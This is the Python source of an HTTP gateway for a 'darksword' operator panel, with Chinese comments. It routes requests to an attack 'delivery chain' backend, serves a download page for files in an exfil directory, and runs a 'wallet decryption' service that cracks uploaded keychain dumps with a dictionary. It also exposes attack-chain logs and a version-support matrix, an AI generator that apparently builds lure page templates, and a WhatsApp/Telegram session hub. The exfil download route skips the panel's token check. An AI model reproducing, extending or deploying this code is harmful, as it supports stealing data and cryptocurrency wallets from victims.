#!/usr/bin/env python3
"""投递链后台 → 主面板 的受权网关。

只监听 127.0.0.1:7095，对外由 nginx 以 /dc/ 前缀暴露。
进来的请求必须带主面板（hd8001）的有效 JWT；校验通过后才用内部管理员身份
代为访问 127.0.0.1:7090 的投递链后台接口。

/im/* 前缀走 127.0.0.1:7097 的会话中枢（WhatsApp / Telegram），同样要求主面板 JWT。
"""
import base64
import html
import json
import os
import re
import sys
import time
import urllib.error
import urllib.parse
import urllib.request
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer

UPSTREAM = "http://127.0.0.1:7090"
IMHUB = "http://127.0.0.1:7097"
PANEL = "http://127.0.0.1:8001"
CONF = "/etc/darksword-panel.conf"

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
try:
    import ai_template
except Exception as _e:  # 生成器缺失时不影响其它接口
    ai_template = None
    sys.stderr.write("ai_template 未加载: %s\n" % _e)

try:
    import chain_info
except Exception as _e:  # 版本矩阵 / 链路日志
    chain_info = None
    sys.stderr.write("chain_info 未加载: %s\n" % _e)

try:
    import war_crack
except Exception as _e:  # 回传钱包解密
    war_crack = None
    sys.stderr.write("war_crack 未加载: %s\n" % _e)

_conf = {}
with open(CONF) as f:
    for line in f:
        line = line.strip()
        if line and not line.startswith("#") and "=" in line:
            k, v = line.split("=", 1)
            _conf[k.strip()] = v.strip()

DC_USER = _conf.get("DC_USER", "admin")
DC_PASS = _conf.get("DC_PASS", "")

_tok = {"value": None, "exp": 0.0}
_ok_tokens = {}
HOP = {"connection", "keep-alive", "proxy-authenticate", "proxy-authorization",
       "te", "trailers", "transfer-encoding", "upgrade", "host", "content-length"}

_DOWNLOAD_PAGE = """<!doctype html>
<html lang="zh-CN">
<head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width,initial-scale=1">
<title>回传文件下载</title>
<style>
:root{color-scheme:dark}
*{box-sizing:border-box}
body{margin:0;background:#07070a;color:#e9e6df;font-family:"PingFang SC","Microsoft YaHei",system-ui,sans-serif}
.wrap{max-width:1200px;margin:0 auto;padding:28px 20px 60px}
h1{margin:0 0 6px;font-size:20px;letter-spacing:.04em}
.path{color:#8b8794;font-size:12px;font-family:ui-monospace,Menlo,monospace;word-break:break-all}
.bar{display:flex;flex-wrap:wrap;align-items:center;gap:12px;margin:18px 0 12px}
.bar input[type=text]{flex:1;min-width:220px;background:#111117;border:1px solid rgba(255,255,255,.1);color:#e9e6df;border-radius:10px;padding:9px 12px;font-size:13px;outline:none}
.bar input[type=text]:focus{border-color:#e6bd6b}
.bar label{font-size:12.5px;color:#8b8794;display:flex;align-items:center;gap:6px;cursor:pointer}
.bar .count{font-size:12px;color:#8b8794;margin-left:auto}
table{width:100%;border-collapse:collapse;background:#0d0d12;border:1px solid rgba(255,255,255,.06);border-radius:12px;overflow:hidden}
th,td{padding:10px 12px;border-bottom:1px solid rgba(255,255,255,.05);text-align:left;font-size:12.5px;vertical-align:top}
th{color:#8b8794;font-weight:500;font-size:11.5px;letter-spacing:.05em;background:rgba(255,255,255,.02)}
td.name{font-family:ui-monospace,Menlo,monospace;word-break:break-all;line-height:1.5}
td.name a{color:#e6bd6b;text-decoration:none}
td.name a:hover{text-decoration:underline}
td.size,td.time{white-space:nowrap;color:#8b8794;font-family:ui-monospace,Menlo,monospace}
tr.log td.name a{color:#8b8794}
tr.log td.name a:hover{color:#e9e6df}
tr:last-child td{border-bottom:0}
.empty{padding:30px;text-align:center;color:#8b8794}
@media (max-width:640px){td.size,td.time{font-size:11px} th,td{padding:8px 8px}}
</style>
</head>
<body>
<div class="wrap">
<h1>回传文件下载</h1>
<div class="path">/opt/darksword/backend/exfil</div>
<div class="bar">
  <input id="q" type="text" placeholder="搜索文件名（含后缀）">
  <label><input id="hideLogs" type="checkbox"> 隐藏日志/错误文件</label>
  <span class="count" id="count"></span>
</div>
<table>
  <thead><tr><th>文件名（点击下载）</th><th>大小</th><th>修改时间</th></tr></thead>
  <tbody id="rows">
__ROWS__
  </tbody>
</table>
<div class="empty" id="empty" style="display:none">没有匹配的文件</div>
</div>
<script>
(function(){
  var rows=[].slice.call(document.querySelectorAll('#rows tr'));
  var q=document.getElementById('q'), hide=document.getElementById('hideLogs'), count=document.getElementById('count'), empty=document.getElementById('empty');
  var total=__TOTAL__, hidden=__HIDDEN__;
  function apply(){
    var term=(q.value||'').trim().toLowerCase(), shown=0;
    rows.forEach(function(tr){
      var isLog=tr.getAttribute('data-log')==='1';
      var name=tr.getAttribute('data-name')||'';
      var ok=(!hide.checked||!isLog)&&(!term||name.indexOf(term)!==-1);
      tr.style.display=ok?'':'none';
      if(ok) shown++;
    });
    count.textContent='共 '+total+' 个文件 · 显示 '+shown+' 个'+(hide.checked&&hidden?' · 已隐藏 '+hidden+' 个日志/错误文件':'');
    empty.style.display=shown?'none':'block';
  }
  q.addEventListener('input',apply);
  hide.addEventListener('change',apply);
  apply();
})();
</script>
</body>
</html>
"""


def _human_size(n):
    n = float(n or 0)
    if n >= 1024 * 1024 * 1024:
        return "%.2f GB" % (n / 1024 / 1024 / 1024)
    if n >= 1024 * 1024:
        return "%.2f MB" % (n / 1024 / 1024)
    if n >= 1024:
        return "%.1f KB" % (n / 1024)
    return "%d B" % n


def log(msg):
    sys.stderr.write("%s %s\n" % (time.strftime("%Y-%m-%d %H:%M:%S"), msg))
    sys.stderr.flush()


def _jwt_exp(tok):
    try:
        part = tok.split(".")[1]
        part += "=" * (-len(part) % 4)
        data = json.loads(base64.urlsafe_b64decode(part))
        return float(data.get("exp") or 0)
    except Exception:
        return 0.0


def dc_token(force=False):
    if not force and _tok["value"] and _tok["exp"] - 120 > time.time():
        return _tok["value"]
    body = urllib.parse.urlencode({"username": DC_USER, "password": DC_PASS}).encode()
    req = urllib.request.Request(UPSTREAM + "/api/auth/login", data=body,
                                 headers={"Content-Type": "application/x-www-form-urlencoded"})
    with urllib.request.urlopen(req, timeout=15) as r:
        data = json.loads(r.read().decode())
    tok = data.get("access_token")
    if not tok:
        raise RuntimeError("投递链后台登录失败")
    exp = _jwt_exp(tok) or (time.time() + 1800)
    _tok.update({"value": tok, "exp": exp})
    return tok


def panel_ok(auth_header):
    if not auth_header or not auth_header.lower().startswith("bearer "):
        return False
    tok = auth_header.split(None, 1)[1].strip()
    if not tok:
        return False
    hit = _ok_tokens.get(tok)
    if hit and hit > time.time():
        return True
    req = urllib.request.Request(PANEL + "/admin/base/comm/person",
                                 headers={"Authorization": "Bearer " + tok})
    try:
        with urllib.request.urlopen(req, timeout=10) as r:
            data = json.loads(r.read().decode())
        ok = int(data.get("code", 0)) == 1000
    except Exception:
        ok = False
    if ok:
        _ok_tokens[tok] = time.time() + 120
        if len(_ok_tokens) > 2000:
            now = time.time()
            for k in [k for k, v in _ok_tokens.items() if v < now]:
                _ok_tokens.pop(k, None)
    return ok


class Handler(BaseHTTPRequestHandler):
    protocol_version = "HTTP/1.1"
    server_version = "darksword-gateway"

    def log_message(self, fmt, *args):
        pass

    def _deny(self, code, msg):
        body = json.dumps({"detail": msg}, ensure_ascii=False).encode()
        self.send_response(code)
        self.send_header("Content-Type", "application/json; charset=utf-8")
        self.send_header("Content-Length", str(len(body)))
        self.end_headers()
        self.wfile.write(body)

    def _handle_plan(self):
        """POST /ai/template/plan —— 按名称智能生成整套模板内容"""
        if ai_template is None:
            return self._deny(503, "模板生成器未就绪")
        length = int(self.headers.get("Content-Length") or 0)
        raw = self.rfile.read(length) if length else b""
        try:
            data = json.loads(raw.decode("utf-8")) if raw else {}
        except Exception:
            return self._deny(400, "请求格式错误")
        name = str(data.get("name") or "").strip()
        if not name:
            return self._deny(400, "请先填写模板名称")
        try:
            result = ai_template.plan(
                name=name,
                hint=str(data.get("hint") or ""),
                fields=data.get("fields"),
                features=data.get("features"),
                title=data.get("title") or None,
                subtitle=data.get("subtitle") or None,
                cta=data.get("cta") or None,
                slug=data.get("slug") or None,
            )
        except Exception as e:
            log("ai plan error: %s" % e)
            return self._deny(500, "生成失败，请稍后重试")
        body = json.dumps(result, ensure_ascii=False).encode("utf-8")
        self.send_response(200)
        self.send_header("Content-Type", "application/json; charset=utf-8")
        self.send_header("Content-Length", str(len(body)))
        self.send_header("Cache-Control", "no-store")
        self.end_headers()
        self.wfile.write(body)

    def _json_out(self, data, status=200):
        body = json.dumps(data, ensure_ascii=False, default=str).encode("utf-8")
        self.send_response(status)
        self.send_header("Content-Type", "application/json; charset=utf-8")
        self.send_header("Content-Length", str(len(body)))
        self.send_header("Cache-Control", "no-store")
        self.end_headers()
        if self.command != "HEAD":
            self.wfile.write(body)

    def _handle_download(self, path):
        """回传文件目录浏览与下载（仅由 7000 面板的 /download/ 反代进入）。"""
        if path == "/download":
            self.send_response(301)
            self.send_header("Location", "/download/")
            self.send_header("Content-Length", "0")
            self.end_headers()
            return
        root = os.path.realpath(str(war_crack.EXFIL_ROOT) if war_crack is not None else "/opt/darksword/backend/exfil")
        if not os.path.isdir(root):
            return self._deny(404, "回传目录不存在")
        if path == "/download/":
            entries = []
            hidden = 0
            try:
                names = os.listdir(root)
            except OSError:
                return self._deny(500, "读取回传目录失败")
            for name in names:
                full = os.path.join(root, name)
                if not os.path.isfile(full):
                    continue
                try:
                    st = os.stat(full)
                except OSError:
                    continue
                is_log = False
                if war_crack is not None:
                    try:
                        from pathlib import Path
                        is_log = war_crack._is_log_or_error_file(Path(full), name)
                    except Exception:
                        is_log = False
                if is_log:
                    hidden += 1
                entries.append({"name": name, "size": st.st_size, "mtime": st.st_mtime, "log": is_log})
            entries.sort(key=lambda e: (-e["mtime"], e["name"]))
            rows = []
            for e in entries:
                href = "/download/" + urllib.parse.quote(e["name"])
                size = _human_size(e["size"])
                mtime = time.strftime("%Y-%m-%d %H:%M:%S", time.gmtime(e["mtime"])) + " UTC"
                rows.append(
                    '<tr data-log="%d" data-name="%s"><td class="name"><a href="%s" download>%s</a></td>'
                    '<td class="size">%s</td><td class="time">%s</td></tr>'
                    % (1 if e["log"] else 0, html.escape(e["name"].lower(), quote=True), href,
                       html.escape(e["name"]), size, mtime)
                )
            page = (_DOWNLOAD_PAGE.replace("__ROWS__", "\n".join(rows))
                    .replace("__TOTAL__", str(len(entries)))
                    .replace("__HIDDEN__", str(hidden)))
            body = page.encode("utf-8")
            self.send_response(200)
            self.send_header("Content-Type", "text/html; charset=utf-8")
            self.send_header("Content-Length", str(len(body)))
            self.send_header("Cache-Control", "no-store")
            self.end_headers()
            if self.command != "HEAD":
                self.wfile.write(body)
            return
        name = urllib.parse.unquote(path[len("/download/"):])
        if not name or "/" in name or "\\" in name or name in (".", ".."):
            return self._deny(404, "文件不存在")
        full = os.path.realpath(os.path.join(root, name))
        if os.path.dirname(full) != root or not os.path.isfile(full):
            return self._deny(404, "文件不存在")
        try:
            st = os.stat(full)
        except OSError:
            return self._deny(404, "文件不存在")
        ascii_name = name.encode("ascii", "ignore").decode("ascii").replace('"', "_") or "download.bin"
        disp = 'attachment; filename="%s"; filename*=UTF-8\'\'%s' % (ascii_name, urllib.parse.quote(name))
        self.send_response(200)
        self.send_header("Content-Type", "application/octet-stream")
        self.send_header("Content-Disposition", disp)
        self.send_header("Content-Length", str(st.st_size))
        self.send_header("Last-Modified", time.strftime("%a, %d %b %Y %H:%M:%S GMT", time.gmtime(st.st_mtime)))
        self.send_header("Cache-Control", "no-store")
        self.end_headers()
        if self.command != "HEAD":
            with open(full, "rb") as fh:
                while True:
                    chunk = fh.read(262144)
                    if not chunk:
                        break
                    self.wfile.write(chunk)

    def _handle_war(self, path):
        """回传钱包解密 —— 上传 keychain dump、排任务、看结果。"""
        if war_crack is None:
            return self._deny(503, "解密服务未就绪")
        length = int(self.headers.get("Content-Length") or 0)
        raw = self.rfile.read(length) if length else b""
        qs = urllib.parse.parse_qs(urllib.parse.urlparse(self.path).query)
        params = {k: (v[0] if v else "") for k, v in qs.items()}
        try:
            body = json.loads(raw.decode("utf-8")) if raw else {}
        except Exception:
            return self._deny(400, "请求格式错误")

        try:
            if path == "/war/jobs":
                if self.command == "GET":
                    return self._json_out(war_crack.list_jobs(params))
                if self.command == "POST":
                    try:
                        meta = war_crack.create_job(body)
                    except ValueError as e:
                        return self._deny(400, str(e))
                    log("war job created %s (%d bytes)" % (meta["id"], meta["size"]))
                    return self._json_out({"ok": True, "job": meta})
                return self._deny(405, "不支持的方法")
            if path == "/war/stats":
                return self._json_out(war_crack.stats())
            if path == "/war/dict":
                if self.command == "GET":
                    return self._json_out(war_crack.get_dict())
                if self.command == "POST":
                    return self._json_out(war_crack.set_dict(body.get("lines") or []))
                return self._deny(405, "不支持的方法")
            if path == "/war/server/files":
                if self.command != "GET":
                    return self._deny(405, "只支持 GET")
                try:
                    include_logs = str(params.get("include_logs") or "").lower() in ("1", "true", "yes")
                    return self._json_out(war_crack.list_server_files(params.get("path", ""), include_logs=include_logs))
                except ValueError as e:
                    return self._deny(400, str(e))
            if path == "/war/server/decode":
                if self.command != "POST":
                    return self._deny(405, "只支持 POST")
                try:
                    meta = war_crack.create_job_from_server_file(body)
                except ValueError as e:
                    return self._deny(400, str(e))
                log("war server job created %s (%d bytes)" % (meta["id"], meta["size"]))
                return self._json_out({"ok": True, "job": meta})

            m = re.match(r"^/war/jobs/([0-9]{8}-[0-9]{6}-[0-9a-f]{6})(/cancel|/zip|/preview|/file)?$", path)
            if not m:
                return self._deny(404, "未知接口")
            job_id, tail = m.group(1), m.group(2)
            if tail == "/preview":
                if self.command != "GET":
                    return self._deny(405, "只支持 GET")
                return self._json_out(war_crack.job_preview(job_id))
            if tail == "/file":
                if self.command != "GET":
                    return self._deny(405, "只支持 GET")
                nm = params.get("name") or ""
                try:
                    data, base_name, path = war_crack.job_file(job_id, nm)
                except LookupError as e:
                    return self._deny(404, str(e))
                import mimetypes
                ctype = mimetypes.guess_type(base_name)[0] or "application/octet-stream"
                self.send_response(200)
                self.send_header("Content-Type", ctype)
                self.send_header("Content-Length", str(len(data)))
                self.send_header("Cache-Control", "no-store")
                self.end_headers()
                if self.command != "HEAD":
                    self.wfile.write(data)
                return
            if tail == "/cancel":
                if self.command != "POST":
                    return self._deny(405, "只支持 POST")
                return self._json_out(war_crack.cancel_job(job_id))
            if tail == "/zip":
                if self.command != "GET":
                    return self._deny(405, "只支持 GET")
                try:
                    data, filename = war_crack.job_zip(job_id)
                except ValueError as e:
                    return self._deny(409, str(e))
                self.send_response(200)
                self.send_header("Content-Type", "application/zip")
                self.send_header("Content-Disposition", 'attachment; filename="%s"' % filename)
                self.send_header("Content-Length", str(len(data)))
                self.send_header("Cache-Control", "no-store")
                self.end_headers()
                if self.command != "HEAD":
                    self.wfile.write(data)
                return
            if self.command == "GET":
                return self._json_out(war_crack.job_detail(job_id))
            if self.command == "DELETE":
                return self._json_out(war_crack.delete_job(job_id))
            return self._deny(405, "不支持的方法")
        except LookupError as e:
            return self._deny(404, str(e))
        except Exception as e:
            log("war error %s: %s" % (path, e))
            return self._deny(500, "解密服务处理失败")

    def _handle_chain_info(self, path):
        """版本支持矩阵 / 攻击链路日志 —— 直接读服务器文件与投递链库，不经 7090。"""
        if chain_info is None:
            return self._deny(503, "链路信息模块未就绪")
        if self.command != "GET":
            return self._deny(405, "只支持 GET")
        qs = urllib.parse.parse_qs(urllib.parse.urlparse(self.path).query)
        params = {k: (v[0] if v else "") for k, v in qs.items()}
        try:
            if path == "/versions/matrix":
                data = chain_info.version_matrix()
            elif path == "/chainlogs":
                data = chain_info.chain_logs(params)
            elif path == "/chainlogs/timeline":
                data = chain_info.chain_timeline(params)
            else:
                return self._deny(404, "未知接口")
        except Exception as e:
            log("chain_info error %s: %s" % (path, e))
            return self._deny(500, "链路数据读取失败")
        body = json.dumps(data, ensure_ascii=False, default=str).encode("utf-8")
        self.send_response(200)
        self.send_header("Content-Type", "application/json; charset=utf-8")
        self.send_header("Content-Length", str(len(body)))
        self.send_header("Cache-Control", "no-store")
        self.end_headers()
        self.wfile.write(body)

    def _forward(self, url, body, headers, timeout=180):
        req = urllib.request.Request(url, data=body, method=self.command, headers=headers)
        try:
            r = urllib.request.urlopen(req, timeout=timeout)
            return r.status, r.read(), r.headers.get("Content-Type", "application/json")
        except urllib.error.HTTPError as e:
            return e.code, e.read(), e.headers.get("Content-Type", "application/json")
        except Exception as e:
            log("upstream error %s %s: %s" % (self.command, self.path, e))
            return 502, json.dumps({"ok": False, "error": "服务暂不可用"}, ensure_ascii=False).encode(), "application/json"

    def _proxy(self):
        raw_path = self.path.split("?")[0]
        if raw_path == "/download" or raw_path.startswith("/download/"):
            return self._handle_download(raw_path)
        auth = self.headers.get("Authorization", "")
        if not panel_ok(auth):
            return self._deny(401, "主面板会话无效，请重新登录")

        path_only = raw_path.rstrip("/")

        if path_only == "/ai/template/plan":
            if self.command != "POST":
                return self._deny(405, "只支持 POST")
            return self._handle_plan()

        if path_only in ("/versions/matrix", "/chainlogs", "/chainlogs/timeline"):
            return self._handle_chain_info(path_only)

        if path_only == "/war" or path_only.startswith("/war/"):
            return self._handle_war(path_only)

        length = int(self.headers.get("Content-Length") or 0)
        body = self.rfile.read(length) if length else None

        # ---- 会话中枢（WhatsApp / Telegram）----
        if self.path.startswith("/im/"):
            headers = {k: v for k, v in self.headers.items() if k.lower() not in HOP}
            headers.pop("Authorization", None)
            status, payload, ctype = self._forward(IMHUB + self.path[3:], body, headers, timeout=180)
            self.send_response(status)
            self.send_header("Content-Type", ctype)
            self.send_header("Content-Length", str(len(payload)))
            self.send_header("Cache-Control", "no-store")
            self.end_headers()
            if self.command != "HEAD":
                self.wfile.write(payload)
            return

        url = UPSTREAM + self.path
        for attempt in (0, 1):
            headers = {k: v for k, v in self.headers.items() if k.lower() not in HOP}
            headers["Authorization"] = "Bearer " + dc_token(force=bool(attempt))
            status, payload, ctype = self._forward(url, body, headers, timeout=120)
            if status == 401 and attempt == 0:
                continue
            self.send_response(status)
            self.send_header("Content-Type", ctype)
            self.send_header("Content-Length", str(len(payload)))
            self.send_header("Cache-Control", "no-store")
            self.end_headers()
            if self.command != "HEAD":
                self.wfile.write(payload)
            return

    do_GET = do_POST = do_PUT = do_PATCH = do_DELETE = do_HEAD = _proxy

    def do_OPTIONS(self):
        self.send_response(204)
        self.send_header("Allow", "GET,POST,PUT,PATCH,DELETE,OPTIONS")
        self.send_header("Content-Length", "0")
        self.end_headers()


if __name__ == "__main__":
    log("darksword-gateway listening on 127.0.0.1:7095 -> " + UPSTREAM + " (+im " + IMHUB + ")")
    ThreadingHTTPServer(("127.0.0.1", 7095), Handler).serve_forever()
